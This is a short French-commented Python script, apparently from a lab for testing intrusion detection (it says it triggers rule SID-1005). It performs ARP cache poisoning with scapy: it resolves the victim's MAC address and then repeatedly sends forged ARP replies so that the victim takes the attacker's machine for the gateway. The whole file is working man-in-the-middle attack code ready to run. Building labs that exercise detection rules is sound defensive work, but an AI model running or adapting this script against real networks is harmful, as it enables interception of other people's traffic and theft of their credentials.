"""
attacks/arp_poison.py — empoisonnement de cache ARP (Man-in-the-Middle).
Usage : sudo python attacks/arp_poison.py 192.168.56.20 192.168.56.1
Fait croire à la victime que l'attaquant est la passerelle. Déclenche SID-1005.
"""
import sys
import time
from scapy.all import ARP, Ether, sendp, srp, conf

conf.verb = 0


def mac_of(ip):
    ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip), timeout=2)
    for _, r in ans:
        return r.hwsrc
    return None


def poison(victim, gateway, rounds=30):
    vmac = mac_of(victim)
    print(f"[arp] empoisonnement : {victim} pense que {gateway} = nous")
    for _ in range(rounds):
        # réponse ARP falsifiée : "gateway est à MA mac"
        pkt = Ether(dst=vmac) / ARP(op=2, psrc=gateway, pdst=victim, hwdst=vmac)
        sendp(pkt)
        time.sleep(1)
    print("[arp] terminé")


if __name__ == "__main__":
    victim = sys.argv[1] if len(sys.argv) > 1 else "192.168.56.20"
    gateway = sys.argv[2] if len(sys.argv) > 2 else "192.168.56.1"
    poison(victim, gateway)
